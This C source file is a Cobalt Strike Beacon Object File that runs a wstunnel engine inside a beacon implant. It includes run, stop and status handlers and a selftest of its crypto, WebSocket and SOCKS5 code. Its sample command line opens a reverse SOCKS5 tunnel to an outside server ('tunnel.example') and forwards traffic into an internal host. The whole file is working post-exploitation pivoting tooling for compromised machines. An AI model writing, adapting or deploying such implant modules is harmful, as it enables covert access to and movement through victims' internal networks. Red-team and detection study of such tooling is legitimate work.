/*
 * wt_bof.c -- the entry points beacon calls.
 *
 * go() is the only one a loader needs. It accepts either the tunnel command
 * line as a plain string, or an int command followed by a string:
 *   1 run      the wstunnel command line
 *   2 stop
 *   3 status   the string may say "log" for every engine log line
 *   4 selftest
 *   5 usage
 * stop, status, selftest and usage are entry points of their own as well, for
 * loaders that can call a function other than go.
 *
 * Everything printed goes through one line builder, so beacon never formats
 * anything but what this file already rendered. The engine never calls beacon
 * from its own thread unless the operator asked for --debug.
 */
#include "wt.h"

enum { WT_CMD_RUN = 1, WT_CMD_STOP, WT_CMD_STATUS, WT_CMD_SELFTEST, WT_CMD_USAGE };

static void say(const char *fmt, ...)
{
    char buf[1024];
    va_list ap;

    va_start(ap, fmt);
    wt_vsnprintf(buf, sizeof buf, fmt, ap);
    va_end(ap);
    WI(BeaconOutput)(CALLBACK_OUTPUT, buf, (int)strlen(buf));
}

static void show_usage(void)
{
    char *buf = (char *)wt_alloc(4096);

    if (!buf) {
        say("wstunnel: out of memory");
        return;
    }
    wt_args_usage(buf, 4096);
    WI(BeaconOutput)(CALLBACK_OUTPUT, buf, (int)strlen(buf));
    wt_free(buf);
}

/* ------------------------------------------------------------ formatting */

/* Howard Hinnant's civil_from_days: days since 1970-01-01 to a calendar date. */
static void fmt_time(uint64_t ms, char *out, size_t cap)
{
    uint64_t secs = ms / 1000;
    long long z = (long long)(secs / 86400) + 719468, era, y;
    unsigned rem = (unsigned)(secs % 86400), doe, yoe, doy, mp, day, month;

    era = (z >= 0 ? z : z - 146096) / 146097;
    doe = (unsigned)(z - era * 146097);
    yoe = (doe - doe / 1460 + doe / 36524 - doe / 146096) / 365;
    y = (long long)yoe + era * 400;
    doy = doe - (365 * yoe + yoe / 4 - yoe / 100);
    mp = (5 * doy + 2) / 153;
    day = doy - (153 * mp + 2) / 5 + 1;
    month = mp + (mp < 10 ? 3 : -9);
    y += (month <= 2);
    wt_snprintf(out, cap, "%04lld-%02u-%02u %02u:%02u:%02u UTC", y, month, day,
                rem / 3600, (rem / 60) % 60, rem % 60);
}

static void fmt_bytes(uint64_t n, char *out, size_t cap)
{
    static const char *unit[4] = { "B", "KB", "MB", "GB" };
    unsigned long long whole = (unsigned long long)n;
    int u = 0;

    while (whole >= 1024 && u < 3) {
        whole >>= 10;
        u++;
    }
    if (!u)
        wt_snprintf(out, cap, "%llu %s", whole, unit[u]);
    else
        wt_snprintf(out, cap, "%llu.%llu %s", whole, (unsigned long long)(((n >> (10 * (u - 1))) & 1023) * 10 >> 10), unit[u]);
}

static void fmt_elapsed(uint64_t ms, char *out, size_t cap)
{
    unsigned s = (unsigned)(ms / 1000);

    if (s < 60)
        wt_snprintf(out, cap, "%us", s);
    else if (s < 3600)
        wt_snprintf(out, cap, "%um %02us", s / 60, s % 60);
    else
        wt_snprintf(out, cap, "%uh %02um", s / 3600, (s / 60) % 60);
}

/* ---------------------------------------------------------- control block */

static LONG ctl_state(wt_ctl *ctl)
{
    LONG st;

    WI(AcquireSRWLockExclusive)(&ctl->lock);
    st = ctl->state;
    WI(ReleaseSRWLockExclusive)(&ctl->lock);
    return st;
}

/* Copies err (which < 0) or log line (which >= 0) out from under the lock. 1 = something was copied. */
static int ctl_text(wt_ctl *ctl, long which, char *buf, size_t cap)
{
    const char *src;
    size_t n;
    int have;

    buf[0] = 0;
    WI(AcquireSRWLockExclusive)(&ctl->lock);
    src = which < 0 ? ctl->err : ctl->log[which % WT_LOG_LINES];
    have = src[0] != 0;
    if (have) {
        n = strlen(src);
        if (n >= cap)
            n = cap - 1;
        memcpy(buf, src, n);
        buf[n] = 0;
    }
    WI(ReleaseSRWLockExclusive)(&ctl->lock);
    return have;
}

static void ctl_release(wt_ctl *ctl)
{
    if (ctl->done_event)
        WI(CloseHandle)(ctl->done_event);
    wt_free(ctl);
}

/* Stops the engine if it is still running, reports its totals and releases the block. */
static int wt_stop(wt_ctl *ctl)
{
    LONG st = ctl_state(ctl);
    char err[256], a[40], b[40];
    uint64_t tx, rx;
    int64_t sessions;
    int failed;

    if (st == WT_STATE_STARTING || st == WT_STATE_RUNNING) {
        ctl->stop = 1;
        if (WI(WaitForSingleObject)(ctl->done_event, 15000) != WAIT_OBJECT_0) {
            say("wstunnel: the engine has not stopped within 15 s; run wstunnel-stop again");
            return -1;
        }
    } else if (WI(WaitForSingleObject)(ctl->done_event, 0) != WAIT_OBJECT_0) {
        say("wstunnel: engine state %ld with no finished worker; left alone", (long)st);
        return -1;
    }
    WI(AcquireSRWLockExclusive)(&ctl->lock);
    tx = ctl->tx_bytes;
    rx = ctl->rx_bytes;
    sessions = ctl->sessions;
    failed = ctl->state == WT_STATE_EXITED_ERROR && ctl->err[0] != 0;
    memcpy(err, ctl->err, sizeof err);
    WI(ReleaseSRWLockExclusive)(&ctl->lock);

    WI(BeaconRemoveValue)(WT_KV_KEY);
    fmt_bytes(tx, a, sizeof a);
    fmt_bytes(rx, b, sizeof b);
    say("wstunnel: stopped; %lld sessions, sent %s, received %s", (long long)sessions, a, b);
    if (failed)
        say("wstunnel: it had exited with an error: %s", err);
    ctl_release(ctl);
    return 0;
}

/* ------------------------------------------------------------------ run */

static void wt_run(wt_ctl *old, const char *cmdline)
{
    wt_cfg *cfg;
    wt_ctl *ctl;
    char err[512], sum[1024];
    int rc, i, started = 0;
    LONG st;

    cfg = (wt_cfg *)wt_alloc(sizeof *cfg);
    if (!cfg) {
        say("wstunnel: out of memory");
        return;
    }
    rc = wt_args_parse(cmdline, cfg, err, sizeof err);
    if (rc == WT_ARGS_HELP) {
        show_usage();
        wt_free(cfg);
        return;
    }
    if (rc < 0) {
        say("wstunnel: %s (wstunnel --help shows the syntax)", err);
        wt_free(cfg);
        return;
    }
    if (old) {
        say("wstunnel: an engine is already running; stopping it first");
        if (wt_stop(old) < 0) {
            wt_free(cfg);
            return;
        }
    }

    ctl = (wt_ctl *)wt_alloc(sizeof *ctl);
    if (!ctl) {
        say("wstunnel: out of memory");
        wt_free(cfg);
        return;
    }
    wt_ctl_init(ctl);
    ctl->done_event = WI(CreateEventW)(NULL, TRUE, FALSE, NULL);
    ctl->started_ms = wt_epoch_ms();
    ctl->debug = cfg->debug;
    wt_ctl_set_state(ctl, WT_STATE_STARTING);

    err[0] = 0;
    if (!ctl->done_event) {
        wt_snprintf(err, sizeof err, "CreateEvent failed (error %lu)", (unsigned long)WI(GetLastError)());
    } else if (!WI(BeaconAddValue)(WT_KV_KEY, ctl)) {
        wt_snprintf(err, sizeof err, "beacon refused to keep the engine handle (that needs Cobalt Strike 4.9 or later)");
    } else if (!wt_persist_spawn(ctl, cfg, err, sizeof err)) {
        /* No worker exists yet, so the handle and control block can be removed safely. */
        WI(BeaconRemoveValue)(WT_KV_KEY);
    } else {
        started = 1;
    }
    if (!started) {
        say("wstunnel: cannot start the engine: %s", err);
        ctl_release(ctl);
        wt_free(cfg);
        return;
    }

    /* Give the engine a moment to bind its listeners, so a port already in use
       is reported here instead of only in the status. */
    for (i = 0; i < 40 && ctl_state(ctl) == WT_STATE_STARTING; i++)
        WI(Sleep)(50);
    st = ctl_state(ctl);
    wt_args_summary(cfg, sum, sizeof sum);
    if (st == WT_STATE_RUNNING) {
        say("wstunnel: running in the background: %s", sum);
        say("wstunnel: wstunnel-status shows the tunnels, wstunnel-stop ends it");
    } else if (st == WT_STATE_EXITED_ERROR) {
        ctl_text(ctl, -1, err, sizeof err);
        say("wstunnel: the engine failed: %s", err);
        wt_stop(ctl);
    } else {
        say("wstunnel: starting: %s", sum);
    }
    wt_free(cfg);
}

/* --------------------------------------------------------------- status */

static const char *state_name(LONG st)
{
    switch (st) {
    case WT_STATE_STARTING: return "starting";
    case WT_STATE_RUNNING: return "running";
    case WT_STATE_EXITING: return "exiting";
    case WT_STATE_EXITED_ERROR: return "exited with an error";
    case WT_STATE_EXITED_STOP: return "stopped";
    default: return "initialising";
    }
}

static void wt_status(wt_ctl *ctl, const char *opt)
{
    char line[WT_STAT_LEN], t[64], e[40], a[40], b[40];
    LONG st, shown, first;
    uint64_t started, tx, rx, total;
    int64_t sessions;
    int stop_flag, i;

    if (!ctl) {
        say("wstunnel: no engine is running");
        return;
    }
    st = ctl_state(ctl);
    WI(AcquireSRWLockExclusive)(&ctl->lock);
    started = ctl->started_ms;
    tx = ctl->tx_bytes;
    rx = ctl->rx_bytes;
    sessions = ctl->sessions;
    stop_flag = ctl->stop;
    total = (uint64_t)ctl->log_count;
    WI(ReleaseSRWLockExclusive)(&ctl->lock);
    /* A bare status shows the tail of the log; "log" shows all of it. */
    shown = (LONG)(total < WT_LOG_LINES ? total : WT_LOG_LINES);
    if (!(opt && wt_streq(opt, "log")) && shown > 8)
        shown = 8;
    first = (LONG)total - shown;

    fmt_time(started, t, sizeof t);
    fmt_elapsed(wt_epoch_ms() - started, e, sizeof e);
    fmt_bytes(tx, a, sizeof a);
    fmt_bytes(rx, b, sizeof b);
    say("wstunnel: %s (started %s, up %s); sessions %lld; sent %s; received %s%s",
        state_name(st), t, e, (long long)sessions, a, b, stop_flag ? "; stop requested" : "");
    for (i = 0; i < WT_NSTAT; i++) {
        if (wt_ctl_line(ctl, i, line, sizeof line) >= 0)
            say("  %s", line);
    }
    if (ctl_text(ctl, -1, line, sizeof line))
        say("wstunnel: error: %s", line);
    for (i = 0; i < shown; i++) {
        if (ctl_text(ctl, first + i, line, sizeof line))
            say("  log: %s", line);
    }
}

/* ------------------------------------------------------------- selftest */

static int g_fail;

static void check(int ok, const char *what, const char *detail)
{
    if (!ok)
        g_fail++;
    if (ok)
        say("  [ok]   %s", what);
    else
        say("  [FAIL] %s: got %s", what, detail);
}

static void hex(const unsigned char *p, size_t n, char *out, size_t cap)
{
    static const char d[] = "0123456789abcdef";
    size_t i;

    if (n * 2 + 1 > cap)
        n = (cap - 1) / 2;
    for (i = 0; i < n; i++) {
        out[2 * i] = d[p[i] >> 4];
        out[2 * i + 1] = d[p[i] & 15];
    }
    out[2 * n] = 0;
}

/* Known-answer checks of the parts the tunnel depends on, run inside the image
   beacon loaded. Expected values come from tools/gen_selftest_vectors.py and
   from RFC 6455 / NIST, never from this code. */
static void wt_selftest(void)
{
    static const char jwt_expect[] =
        "eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9."
        "eyJpZCI6IjAxOTBhNWUwLTEyMzQtN2FiYy04ZGVmLTAxMjM0NTY3ODlhYiIsInAiOnsiUmV2ZXJzZVNvY2tzNSI6eyJ0aW1lb3V0Ijp7InNlY3MiOjMwLCJuYW5vcyI6MH0sImNyZWRlbnRpYWxzIjpudWxsfX0sInIiOiIwLjAuMC4wIiwicnAiOjEwODB9"
        ".-mmAaRllORDdosHKf9XnxIEt4G6N66VS5iGEpJp1Efg";
    static const char cookie_expect[] =
        "eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9."
        "eyJwIjp7IlVkcCI6eyJ0aW1lb3V0Ijp7InNlY3MiOjQ1LCJuYW5vcyI6MTIzfX19LCJyIjoiWzIwMDE6ZGI4OjoxXSIsInJwIjo1MzUzfQ"
        ".NSbofa9DtFCUzSIHvC51a0AhYcqnqf3HFNfLbYZZayw";
    static const char cmdline[] = "wss://tunnel.example:8443 -R socks5://0.0.0.0:1080?login=u&password=p "
                                  "--websocket-mask-frame -L tcp://127.0.0.1:8080:web.internal:80";
    static const unsigned char greet[] = { 5, 1, 0 }, conn[] = { 5, 1, 0, 1, 127, 0, 0, 1, 4, 56 };
    static const unsigned char conn_dom[] = { 5, 1, 0, 3, 9, 'l', 'o', 'c', 'a', 'l', 'h', 'o', 's', 't', 4, 56 };
    static const unsigned char conn6[] = { 5, 1, 0, 4, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 1, 4, 56 };
    static const unsigned char greet_up[] = { 5, 1, 2 }, upass[] = { 1, 2, 'u', '1', 2, 'p', '1' };
    const unsigned char key[16] = { 0, 1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13, 14, 15 };
    unsigned char md[32], r1[16], r2[16], *big;
    char got[1024], detail[128];
    wt_buf out;
    wt_socks_req req;
    wt_jwt_dest dest;
    wt_cfg *cfg;
    CredHandle cred;
    size_t i;
    int r, ok;

    say("wstunnel BOF %s selftest (x64)", WT_VERSION);
    g_fail = 0;

    wt_sha256("abc", 3, md);
    hex(md, 32, got, sizeof got);
    check(wt_streq(got, "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad"), "sha-256", got);

    wt_sha1("abc", 3, md);
    hex(md, 20, got, sizeof got);
    check(wt_streq(got, "a9993e364706816aba3e25717850c26c9cd0d89d"), "sha-1", got);

    wt_hmac_sha256("key", 3, "The quick brown fox jumps over the lazy dog", sizeof "The quick brown fox jumps over the lazy dog" - 1, md);
    hex(md, 32, got, sizeof got);
    check(wt_streq(got, "f7bc83f430538424b13298e6aa6fb143ef4d59a14946175997479dbc2d1a3cd8"), "hmac-sha256", got);

    wt_b64_encode((const unsigned char *)"hello", 5, got, 0);
    check(wt_streq(got, "aGVsbG8="), "base64", got);
    md[0] = 0xFB; md[1] = 0xFF;
    wt_b64_encode(md, 2, got, 1);
    check(wt_streq(got, "-_8"), "base64url", got);
    r = wt_b64_decode("aGVsbG8", 7, md, sizeof md);
    check(r == 5 && !memcmp(md, "hello", 5), "base64 decode", "wrong length or bytes");

    r = wt_ws_accept("dGhlIHNhbXBsZSBub25jZQ==", got);
    check(r == 0 && wt_streq(got, "s3pPLMBiTxaQ9kYGzzhZRbK+xOo="), "websocket accept key (RFC 6455 1.3)", got);

    got[0] = 0;
    wt_jwt_build(got, sizeof got, "0190a5e0-1234-7abc-8def-0123456789ab", WT_P_REVERSE_SOCKS5, 30, 0, NULL, NULL, "0.0.0.0", 1080, key);
    check(wt_streq(got, jwt_expect), "tunnel token, HS256", got);
    r = (int)wt_jwt_build(got, sizeof got, NULL, WT_P_REVERSE_TCP, 0, 0, NULL, NULL, "::", 53, key);
    check(r > 0 && strlen(got) == (size_t)r, "tunnel token with a fresh id and an IPv6 bind", got);
    memset(got, 'A', 16);
    got[16] = 0;
    r = (int)wt_jwt_build(got, 16, NULL, WT_P_TCP, 0, 0, NULL, NULL, "h", 1, key);
    check(r == 0 && got[15] == 'A', "a token that cannot fit is refused and leaves the buffer alone", got);

    memset(&dest, 0xAA, sizeof dest);
    r = wt_jwt_read_dest(cookie_expect, strlen(cookie_expect), &dest);
    ok = r == 0 && dest.has_dest && dest.is_udp && dest.port == 5353 && dest.timeout_sec == 45 &&
         wt_streq(dest.host, "2001:db8::1");
    wt_snprintf(detail, sizeof detail, "r=%d udp=%d port=%d to=%d host=%s", r, dest.is_udp, dest.port, dest.timeout_sec, dest.host);
    check(ok, "destination read from the token the server returns", detail);

    wb_init(&out);
    big = (unsigned char *)wt_alloc(70000);
    check(big != NULL, "heap", "");
    if (big) {
        memset(big, 0x41, 70000);
        ws_put_frame(&out, WS_BINARY, big, 200, 0);
        check(wb_len(&out) == 204 && wb_data(&out)[0] == 0x82 && wb_data(&out)[1] == 126 &&
              wb_data(&out)[2] == 0 && wb_data(&out)[3] == 200, "frame of 200 bytes uses the 16-bit length", "");
        wb_reset(&out);
        ws_put_frame(&out, WS_BINARY, "abc", 3, 0);
        ok = wb_len(&out) == 5 && wb_data(&out)[0] == 0x82 && wb_data(&out)[1] == 3 && !memcmp(wb_data(&out) + 2, "abc", 3);
        check(ok, "small binary frame", "");
        wb_reset(&out);
        ws_put_frame(&out, WS_BINARY, big, 70000, 0);
        ok = wb_len(&out) == 70010 && wb_data(&out)[1] == 127 && !memcmp(wb_data(&out) + 2, "\0\0\0\0\0\x01\x11\x70", 8);
        check(ok, "frame over 65535 bytes uses the 64-bit length", "");
        wb_reset(&out);
        ws_put_frame(&out, WS_BINARY, big, 4, 1);
        ok = wb_len(&out) == 10 && wb_data(&out)[1] == 0x84;
        for (i = 0; ok && i < 4; i++)
            ok = wb_data(&out)[6 + i] == (unsigned char)(0x41 ^ wb_data(&out)[2 + i]);
        check(ok, "masked client frame", "");
        wt_free(big);
    }
    wb_free(&out);

    memset(&req, 0, sizeof req);
    r = wt_socks5_parse(greet, sizeof greet, NULL, NULL, &req);
    ok = r == 0 && req.stage == 1 && req.method == 0 && req.consumed == 3;
    check(ok, "socks5 greeting without credentials", "");
    r = wt_socks5_parse(conn, sizeof conn, NULL, NULL, &req);
    ok = r == 1 && req.stage == 2 && req.cmd == 1 && req.atyp == 1 && req.port == 1080 && wt_streq(req.host, "127.0.0.1");
    wt_snprintf(detail, sizeof detail, "r=%d stage=%d cmd=%d port=%d host=%s", r, req.stage, req.cmd, req.port, req.host);
    check(ok, "socks5 CONNECT request", detail);

    memset(&req, 0, sizeof req);
    wt_socks5_parse(greet, sizeof greet, NULL, NULL, &req);
    r = wt_socks5_parse(conn_dom, sizeof conn_dom, NULL, NULL, &req);
    ok = r == 1 && req.cmd == 1 && req.atyp == 3 && req.port == 1080 && wt_streq(req.host, "localhost") &&
         req.consumed == sizeof conn_dom;
    wt_snprintf(detail, sizeof detail, "r=%d atyp=%d port=%d host=%s", r, req.atyp, req.port, req.host);
    check(ok, "socks5 CONNECT request naming a host", detail);
    memset(&req, 0, sizeof req);
    wt_socks5_parse(greet, sizeof greet, NULL, NULL, &req);
    r = wt_socks5_parse(conn6, sizeof conn6, NULL, NULL, &req);
    ok = r == 1 && req.atyp == 4 && req.port == 1080 && wt_streq(req.host, "::1");
    wt_snprintf(detail, sizeof detail, "r=%d atyp=%d port=%d host=%s", r, req.atyp, req.port, req.host);
    check(ok, "socks5 CONNECT request with an IPv6 address", detail);
    {
        static const unsigned char dgram[] = { 0, 0, 0, 3, 9, 'l', 'o', 'c', 'a', 'l', 'h', 'o', 's', 't', 4, 56, 1, 2, 3 };
        static const unsigned char dgram4[] = { 0, 0, 0, 1, 127, 0, 0, 1, 4, 56, 9 };
        unsigned char built[64];
        char host[256];
        int port = 0, bn;
        size_t hlen = 0;
        r = wt_socks_udp_parse(dgram, sizeof dgram, host, sizeof host, &port, &hlen);
        ok = r == 0 && hlen == 16 && port == 1080 && wt_streq(host, "localhost");
        wt_snprintf(detail, sizeof detail, "r=%d hdr=%d port=%d host=%s", r, (int)hlen, port, host);
        check(ok, "socks5 udp datagram naming a host", detail);
        r = wt_socks_udp_parse(dgram4, sizeof dgram4, host, sizeof host, &port, &hlen);
        ok = r == 0 && hlen == 10 && port == 1080 && wt_streq(host, "127.0.0.1");
        wt_snprintf(detail, sizeof detail, "r=%d hdr=%d port=%d host=%s", r, (int)hlen, port, host);
        check(ok, "socks5 udp datagram with an IPv4 address", detail);
        bn = wt_socks_udp_build(built, sizeof built, "localhost", 1080);
        ok = bn == (int)sizeof dgram - 3 && !memcmp(built, dgram, (size_t)bn);
        check(ok, "socks5 udp datagram header is built as it was read", "");
    }

    memset(&req, 0, sizeof req);
    r = wt_socks5_parse(greet_up, sizeof greet_up, "u1", "p1", &req);
    ok = r == 0 && req.stage == 4 && req.method == 2;
    check(ok, "socks5 greeting selects username/password", "");
    r = wt_socks5_parse(upass, sizeof upass, "u1", "p1", &req);
    ok = r == 1 && req.stage == 5 && req.up_ok && req.consumed == sizeof upass;
    check(ok, "socks5 username/password accepted", "");
    memset(&req, 0, sizeof req);
    r = wt_socks5_parse(greet, sizeof greet, "u1", "p1", &req);
    ok = r == 1 && req.stage == 3;
    check(ok, "socks5 client offering no password is refused", "");

    cfg = (wt_cfg *)wt_alloc(sizeof *cfg);
    if (cfg) {
        r = wt_args_parse(cmdline, cfg, got, sizeof got);
        ok = r == 0 && cfg->tls && wt_streq(cfg->host, "tunnel.example") && cfg->port == 8443 && cfg->mask_frames &&
             cfg->n_rt == 1 && cfg->rt[0].type == WT_PROTO_SOCKS5 && cfg->rt[0].bind_port == 1080 &&
             wt_streq(cfg->rt[0].login, "u") && wt_streq(cfg->rt[0].password, "p") &&
             cfg->n_lt == 1 && cfg->lt[0].type == WT_PROTO_TCP && cfg->lt[0].bind_port == 8080 &&
             wt_streq(cfg->lt[0].dest, "web.internal") && cfg->lt[0].dest_port == 80 && !cfg->verify_cert;
        wt_snprintf(detail, sizeof detail, "r=%d %s", r, got);
        check(ok, "command line", detail);
        r = wt_args_parse("-R socks5://0.0.0.0:1080", cfg, got, sizeof got);
        check(r < 0, "a command line without a server is rejected", got);
        wt_free(cfg);
    }

    ok = wt_rand_bytes(r1, sizeof r1) == 0 && wt_rand_bytes(r2, sizeof r2) == 0 && memcmp(r1, r2, sizeof r1) != 0;
    check(ok, "random bytes", "");
    ok = wt_tls_cred_init(&cred) == 0;
    check(ok, "schannel credentials (secur32)", "");
    if (ok)
        WI(FreeCredentialsHandle)(&cred);

    if (g_fail)
        say("selftest: %d check(s) FAILED", g_fail);
    else
        say("selftest: all checks passed");
}

/* ---------------------------------------------------------------- entries */

static void wt_dispatch(int cmd, const char *text)
{
    wt_ctl *ctl = (wt_ctl *)WI(BeaconGetValue)(WT_KV_KEY);

    switch (cmd) {
    case WT_CMD_STOP:
        if (ctl)
            wt_stop(ctl);
        else
            say("wstunnel: no engine is running");
        break;
    case WT_CMD_STATUS: wt_status(ctl, text); break;
    case WT_CMD_SELFTEST: wt_selftest(); break;
    case WT_CMD_USAGE: show_usage(); break;
    default: wt_run(ctl, text); break;
    }
}

/*
 * args is either the command line as a string, or an int command followed by
 * a string. The text is copied before use and never read past the end of the
 * buffer beacon handed us, packed argument or not.
 */
static void wt_main(char *args, int alen, int default_cmd)
{
    static const char empty[] = "";
    datap parser;
    char *text = (char *)empty;
    const char *p = NULL;
    int cmd = default_cmd, n;

    /* Nothing may call out before the table exists, in this image or in the copy. */
    wt_fill_imports();
    if (args && alen > 0) {
        if (alen >= 4) {
            WI(BeaconDataParse)(&parser, args, alen);
            n = WI(BeaconDataInt)(&parser);
            if (n >= WT_CMD_RUN && n <= WT_CMD_USAGE) {
                cmd = n;
                /* bof_pack "z" has a four-byte length prefix. Extract advances
                   over it and returns the actual string pointer. */
                p = WI(BeaconDataExtract)(&parser, NULL);
            } else {
                /* Loader entry points may also pass an ordinary string. */
                p = args;
            }
        } else {
            p = args;
        }
    }
    if (p && p >= args && p < args + alen) {
        size_t len = 0, room = (size_t)(args + alen - p);

        while (len < room && p[len])
            len++;
        text = (char *)wt_alloc(len + 1);
        if (text) {
            memcpy(text, p, len);
            text[len] = 0;
        } else {
            text = (char *)empty;
        }
    }
    wt_dispatch(cmd, text);
    if (text != empty)
        wt_free(text);
}

void go(char *args, int alen) { wt_main(args, alen, WT_CMD_RUN); }
void stop(char *args, int alen) { wt_main(args, alen, WT_CMD_STOP); }
void status(char *args, int alen) { wt_main(args, alen, WT_CMD_STATUS); }
void selftest(char *args, int alen) { wt_main(args, alen, WT_CMD_SELFTEST); }
void usage(char *args, int alen) { wt_main(args, alen, WT_CMD_USAGE); }
